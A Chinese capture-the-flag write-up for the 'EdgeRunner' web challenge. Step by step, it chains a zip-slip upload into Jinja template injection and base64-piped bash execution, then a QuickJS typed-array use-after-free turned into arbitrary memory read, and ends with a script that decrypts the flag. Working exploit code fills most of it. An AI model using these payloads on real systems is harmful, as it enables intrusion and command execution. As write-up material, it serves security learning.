---
title: "EdgeRunner"
ctf: "CISCN"
date: 2026-12-27
category: web
difficulty: hard
points: 1000
flag_format: "flag{...}"
author: "lead"
---

# EdgeRunner Writeup

## 摘要

EdgeRunner 是一套把 JavaScript 函数部署到边缘节点的平台。控制台显示 `Security Status: Patched`，但节点日志显示修复包被错误回滚，实际仍运行有漏洞的 `quickjs-2026-06-04`。

攻击链：

1. `POST /api/v1/functions/deploy` 的解压存在 zip-slip，覆盖 Jinja 模板，拿到 `www-data` 命令执行；
2. 读 `config.py` 取得内部 token，解密 `/app/cache/.chunks/edgerunner` 的 27 个 AES-256-GCM 分块，还原出节点运行时；
3. 逆向运行时，发现 `ArrayBuffer.detach` 后 `typed_array_is_oob` 的检查被破坏，得到 UAF；
4. 用 64-byte 分配块复用把 Uint8Array 长度从 56 改成 255，再改 `JSArrayBuffer->data`，读取运行时已用 root 预加载并加密的 `/app/flag`；
5. 逆出运行时的 32 轮 Feistel-CBC 加密，解出 flag。

最终 flag：

```text
flag{脱敏}
```

---

## 1. Web RCE：zip-slip 覆盖 Jinja 模板

`app.py` 的部署接口对 zip 成员名没有做规范化：

```python
for member in file_list:
    member_path = os.path.join(deploy_dir, member)   # member 可以是 ../../templates/404.html
    ...
    with zf.open(member) as source, open(member_path, 'wb') as target:
        shutil.copyfileobj(source, target)
```

把模板内容设为下面的 Jinja SSTI payload：

```jinja2
{{ config.__class__.__init__.__globals__["os"].popen(request.args.get("c","")).read() }}SSTE1NF
```

`/zz` 没有对应路由，会进入 Flask 的 404 处理器并 `render_template('404.html')`，因此 payload 随 404 模板执行。部署一个带路径穿越成员的 zip，覆盖所有模板（共享环境下模板会被其他队伍反复覆盖，因此我们每秒重写一次 404、releases、dashboard 等模板）：

```python
import io, zipfile, requests

HOST = "http://web-9f4f634d10.ccb.xctf.org.cn"
payload = '{{ config.__class__.__init__.__globals__["os"].popen(request.args.get("c","")).read() }}SSTE1NF'

buf = io.BytesIO()
with zipfile.ZipFile(buf, "w") as z:
    for name in ["404.html", "releases.html", "dashboard.html",
                 "functions.html", "new_function.html", "settings.html"]:
        z.writestr("../../templates/" + name, payload)

requests.post(
    HOST + "/api/v1/functions/deploy",
    data={"name": "zzrepair"},
    files={"package": ("tpl.zip", buf.getvalue())},
)
```

之后用 GET 参数传命令（参数值可以是 base64 包裹的 bash 命令）：

```python
import base64, requests

def rce(cmd):
    c = "echo %s | base64 -d | bash" % base64.b64encode(cmd.encode()).decode()
    return requests.get(HOST + "/zz", params={"c": c}).text
```

（`/zz` 返回 HTTP 404 是正常的，因为这是 404 模板执行的结果。）

通过 RCE 读取 `/app/web/app.py`、`config.py`、`pkgproto.py`、`gen_chunks.py`、`/start.sh`、`/etc/xinetd.d/edgerunner`、`/tmp/update.log`。关键信息：

```python
INTERNAL_API_TOKEN = 'edgerunner_internal_a7b3c9d2e8f1'
PACKAGE_KEY_INFO   = b'edgerunner-package-v1'
```

`/tmp/update.log` 里有一段推翻控制台说法的记录：

```text
2026-10-03  PATCH     runtime replaced: ... <- quickjs-2026-06-04-patched
2026-10-05  ROLLBACK  runtime replaced: ... <- quickjs-2026-06-04
2026-10-05  WARN      CVE-2026-41337 is NOT patched on this node:
                      typed array use-after-free after ArrayBuffer detach
                      (typed_array_is_oob bypass), arbitrary read/write
```

节点 xinetd 服务的原始配置（保存在 `/tmp/edgerunner.bak`）说明：运行时以 root 启动、预加载加密后的 flag，然后降权到 uid 1000 (`ctf`) 才解析 JavaScript。因此 JS 里不能直接读 `/app/flag`，但 flag 的密文已经在进程内存里。

---

## 2. 解密节点运行时包

`app.py` 规定 `edgerunner` 包走 challenge-response：

1. `GET /api/v1/packages/edgerunner/challenge` 得 nonce；
2. `proof = HMAC-SHA256(INTERNAL_API_TOKEN, nonce.encode()).hexdigest()`；
3. `POST /api/v1/packages/edgerunner/session` 用 `{nonce, proof}` 换 session id；
4. 带 `X-Session` 依次下载 `/chunk/<seq>`，共 27 个 AES-256-GCM 密文块。

密钥派生来自 `pkgproto.py`：

```python
pnonce = sha256(b'edgerunner-pkg-nonce-v1|edgerunner').digest()[:16]
key    = HKDF-SHA256(
    ikm  = INTERNAL_API_TOKEN.encode(),
    salt = pnonce,
    info = b'edgerunner-package-v1|edgerunner',
    len  = 32,
)
```

每个块的 GCM nonce 与 AAD：

```python
nonce = pnonce[:8] + seq.to_bytes(4, 'big')
aad   = b'edgerunner|' + pnonce + seq.to_bytes(4, 'big') \
        + (len(ciphertext) - 16).to_bytes(4, 'big')
```

用 `cryptography.hazmat.primitives.ciphers.aead.AESGCM` 解密并顺序拼接，得到

- 大小：`3513384` 字节
- SHA-256：`aa9405dac5c79a7c4efb4e011a5ff135ece390c409d79b854819d44fd970b763`
- 类型：静态链接、已 strip 的 Linux x86-64 ELF
- 字符串中有 `QuickJS version 2026-06-04`

`/app/cache/.chunks/edgerunner/*.bin` 本身对 www-data 可读（644），所以拿到 token 后也可以直接用 RCE 读块文件解密；走 API 只是题目设计的标准路径。

---

## 3. 漏洞：QuickJS typed array UAF

将二进制和 QuickJS 2026-06-04 源码对照，改动集中在两个函数。

### 3.1 `js_array_buffer_update_typed_arrays`（0x404490）

正常逻辑在 detach 后会把所有视图的 `count` 清零并把 `ptr` 置 NULL。该 binary 里对 **Uint8Array、非 resizable ArrayBuffer、detach 后 byte_length 为 0** 的情况多了一个分支：

```c
/* 反编译逻辑 */
if (p->class_id == JS_CLASS_UINT8_ARRAY &&
    !ta->track_rab && abuf->max_byte_length < 0 &&
    abuf->byte_length == 0) {
    p->u.array.count = 1;   // 不是 0
    // p->u.array.u.ptr 保留旧指针，没有清零
}
```

### 3.2 `typed_array_is_oob`（0x404610）

```c
if (abuf->detached)
    return p->u.array.count == 0 || p->u.array.u.ptr == NULL;
```

所以 detach 之后的 Uint8Array 仍然 `length == 1`，且 `t[0]` 会读写已释放的旧 data 指针。

`JSArrayBuffer` / `JSObject` / `JSTypedArray` 的大小分别为 56、64、48 字节。QuickJS 自己的 small-block allocator 在每个请求外加 8 字节头，因此：

| 对象 | 请求大小 | 命中 block class |
|---|---:|---:|
| `JSArrayBuffer` 结构体 | 56 | 64 |
| `ArrayBuffer(56)` 的 data | 56 | 64 |
| `JSObject` | 64 | 72 |
| `JSTypedArray` | 48 | 56 |

即 56-byte 的 ArrayBuffer 数据块和 `JSArrayBuffer` 结构体共用 64-byte block class。这是 UAF 能升级成 OOB 的关键。

---

## 4. UAF → OOB → 任意读

### 4.1 把新 ArrayBuffer 的结构体放回 UAF 洞

```js
let a = new ArrayBuffer(56);
let t = new Uint8Array(a);
a.transfer(0);              // a.data 的 64-class 块被释放；t.count=1，t.ptr 悬空

let b = new ArrayBuffer(56); // b 的 JSArrayBuffer(56) 复用刚释放的块
// 此时 t[0] === 56 （b.byte_length 的低字节）
t[0] = 255;                 // b.byte_length: 56 -> 255
let v = new Uint8Array(b);  // 合法长度 255 的 OOB 视图（实际 data 只有 56 字节）
```

注意 `a.transfer(0)` 与 `let b` 之间不能 `print` 或创建字符串；那些操作也会申请 64-class block，把刚释放的洞抢走。验证：不插入操作时 `t[0]` 打印为 `56`，否则可能是 `0`。

### 4.2 在 255 字节 OOB 窗口里找 ArrayBuffer 结构体

连续申请 20 个 `new ArrayBuffer(64)`。每个的 `JSArrayBuffer` 结构体占一个 64-class block；其中的 `byte_length=64`、`max_byte_length=-1` 可作指纹：

```text
40 00 00 00 ff ff ff ff
```

扫描 `v` 的 248 个可能位置。本实例命中 `p = 64, 128, 192`。

`JSArrayBuffer` 的 `data` 指针在结构体偏移 `+0x10`，所以用 `v[p+16 .. p+24]` 改写该指针：

```js
let a = new ArrayBuffer(56);
let t = new Uint8Array(a);
a.transfer(0);
let b = new ArrayBuffer(56);
t[0] = 255;
let v = new Uint8Array(b);

let cs = [];
for (let j = 0; j < 20; j++) cs.push(new ArrayBuffer(64));

let p = -1;
for (let i = 0; i < 248; i++) {
  if (v[i] == 0x40 && v[i+1] == 0 && v[i+2] == 0 && v[i+3] == 0 &&
      v[i+4] == 255 && v[i+5] == 255 && v[i+6] == 255 && v[i+7] == 255) {
    p = i; break;
  }
}

let orig = [];
for (let i = 0; i < 8; i++) orig.push(v[p+16+i]);

// 把这个 ArrayBuffer 的 data 指针改成 0x758880
let addr = 0x758880;
for (let i = 0; i < 8; i++) { v[p+16+i] = addr % 256; addr = Math.floor(addr / 256); }

// 哪个 cs[j] 的视图现在指向 0x758880？第 0 字节是密文长度 0x30。
let w = -1;
for (let j = 0; j < cs.length; j++) {
  let q = new Uint8Array(cs[j]);
  if (q[0] === 48) { w = j; break; }
}
print('p=' + p + ' w=' + w);

let q = new Uint8Array(cs[w]);
let dump = '';
for (let i = 0; i < 64; i++) dump += q[i].toString(16).padStart(2, '0') + ' ';
print('DUMP ' + dump);

// 还原，防止退出时 GC 触碰伪造的 data 指针
for (let i = 0; i < 8; i++) v[p+16+i] = orig[i];
t[0] = 56;
```

本实例 `p=64, w=1`，读出的 64 字节为：

```text
30 00 00 00 00 00 00 00                  # 8 字节：密文长度 48
86 6f 8e 3a bb c5 f3 4f 65 cb 36 ff 5e f7 ed ab
5c df fa b9 b7 9a 9d 7f 0d a0 02 bc aa e5 be f2
dc e7 45 c9 9b c1 b2 83 fd 4e 00 4c 0b 7b 84 1f
                                           # 后面 8 字节为零
```

可以直接通过内部 JS 执行 API 发送代码（token 来自 `config.py`）：

```bash
curl -sS http://web-9f4f634d10.ccb.xctf.org.cn/api/v1/internal/execute-js \
  -H 'Content-Type: application/json' \
  -H 'X-Internal-Token: edgerunner_internal_a7b3c9d2e8f1' \
  --data '{"code":"print(1+2)"}'
```

---

## 5. 加密 flag 的正向逻辑与逆向

### 5.1 预加载流程

`main` (0x401e30) 里的启动逻辑做了下面几件事：

1. 用 `sub_4036b0` 生成 32 个轮密钥（伪随机式递归，S-box 在 0x60c720，常数字在 0x60c6a4）；
2. 把轮密钥按 4-byte word 反序后，对 `0x60c850` 的 16 字节常量跑一次 `sub_402ed0`；
3. 结果与 16 字节常量 `0x60c840`（字符串 `"not a TypedArray"`）逐字节异或，得到 `/app/flag\x07\x07...`，用最后一字节 `7` 截断，得到路径 `/app/flag`；
4. 以 root 打开并读取 `/app/flag`，去掉末尾 `\r`/`\n`，此时明文长 38 字节；
5. 用 IV `"not a TypedArray"` 做 CBC 加密，PKCS#7 padding（补 `0x0a` 十次）；
6. 把补齐长度 `0x30` 写入 `0x758880`，48 字节密文写到 `0x758888`，然后才降权到 `ctf`。

### 5.2 32 轮 block cipher

输入 16 字节按大端拆成四个 32 位字 `(w0,w1,w2,w3)`。对 `i = 0..31`：

```text
x = w1 ^ w2 ^ w3 ^ k[i]
s = S[x & 0xff] | S[(x >> 8) & 0xff] << 8
  | S[(x >> 16) & 0xff] << 16 | S[(x >> 24) & 0xff] << 24
F = s ^ ror32(s, 15) ^ rol32(s, 3) ^ rol32(s, 9) ^ ror32(s, 9)
(w0,w1,w2,w3) = (w1, w2, w3, w0 ^ F)
```

32 轮结束后，四个 word **反序**按大端打包输出。解密时先反序恢复最终状态，再对 `i=31..0` 做逆轮：

```text
给定 (A,B,C,D) = 一轮输出
上一轮 (a,b,c,d) = (D ^ F(A,B,C,k[i]), A, B, C)
```

### 5.3 完整解密脚本

把运行时还原为 `edgerunner_runtime` 后运行：

```python
import struct

RAW = open("edgerunner_runtime", "rb").read()

def at(va, n):
    # 静态 ELF: .rodata 的 VMA 0x60c000 对应文件偏移 0x20c000
    return RAW[va - 0x400000: va - 0x400000 + n]

S = at(0x60c720, 256)                        # 256-byte S-box
U = struct.unpack("<31I", at(0x60c6a4, 124))  # 轮密钥生成常量
M = 0xffffffff

def rol32(x, n): return ((x << n) | (x >> (32 - n))) & M
def ror32(x, n): return ((x >> n) | (x << (32 - n))) & M

def sbox32(v):
    return (S[v & 255] | (S[(v >> 8) & 255] << 8) |
            (S[(v >> 16) & 255] << 16) | (S[(v >> 24) & 255] << 24))

# sub_4036b0 生成 32 轮密钥（正常加密顺序）
def make_keys():
    v2, v3 = 0xfa81c441, 0x2a1a0e7e
    v4, v5, v6 = 0x95a3bd4f, 0xaa9af587, 0x6a5a46b6
    keys = []
    for i in range(32):
        s = sbox32(v5 ^ v6 ^ v4 ^ v2)
        v9 = v3 ^ ror32(s, 15) ^ rol32(s, 7) ^ s
        keys.append(v9)
        if i == 31:
            break
        v2 = U[i]
        v3 = v6
        v6 = v5
        v5 = v4
        v4 = v9
    return keys

KEYS = make_keys()
IV = b"not a TypedArray"

def F(b, c, d, k):
    s = sbox32(b ^ c ^ d ^ k)
    return (s ^ ror32(s, 15) ^ rol32(s, 3) ^ rol32(s, 9) ^ ror32(s, 9)) & M

def decrypt_block(blk):
    w = list(struct.unpack(">4I", blk))[::-1]   # 撤销输出 word 反序
    for i in range(31, -1, -1):
        A, B, C, D = w
        w = [D ^ F(A, B, C, KEYS[i]), A, B, C]
    return struct.pack(">4I", *w)

# 从 0x758888 读出的 48 字节密文
CT = bytes.fromhex(
    "866f8e3abbc5f34f65cb36ff5ef7edab"
    "5cdffab9b79a9d7f0da002bcaae5bef2"
    "dce745c99bc1b283fd4e004c0b7b841f"
)

out = b""
prev = IV
for i in range(0, len(CT), 16):
    block = CT[i:i + 16]
    out += bytes(a ^ b for a, b in zip(decrypt_block(block), prev))
    prev = block

pad = out[-1]
print(out[:-pad].decode())
```

输出：

```text
flag{脱敏}
```

---

## 6. 关键点小结

- 控制台和修复状态不可信，必须对照 `/tmp/update.log` 的真实运行记录；
- zip-slip 不校验成员路径，配上 `TEMPLATES_AUTO_RELOAD`，一次部署即可把 404 模板变成 Jinja SSTI；
- `edgerunner` 包的下载协议虽有 HMAC challenge，但密钥就藏在可读的 `config.py` 中；
- 漏洞本质是 QuickJS detach 后仍把 `Uint8Array` 的 `count` 置 1，并且 OOB 检查被改成 `count==0 || ptr==NULL` 才报错；
- QuickJS 的 8 字节 block header 让 56-byte `JSArrayBuffer` 和 56-byte data 落在同一个 64-byte class，UAF 洞能直接被新 ArrayBuffer 结构体复用；
- 改 `byte_length` 只写低字节即可把 56 变 255，再改 `JSArrayBuffer.data` 为 0x758880 就是任意读；
- flag 的明文不会出现在 JS heap 中——运行时只保留 CBC 密文；必须逆出 S-box、轮密钥生成和奇特的 word 反序输出规则才能解密。
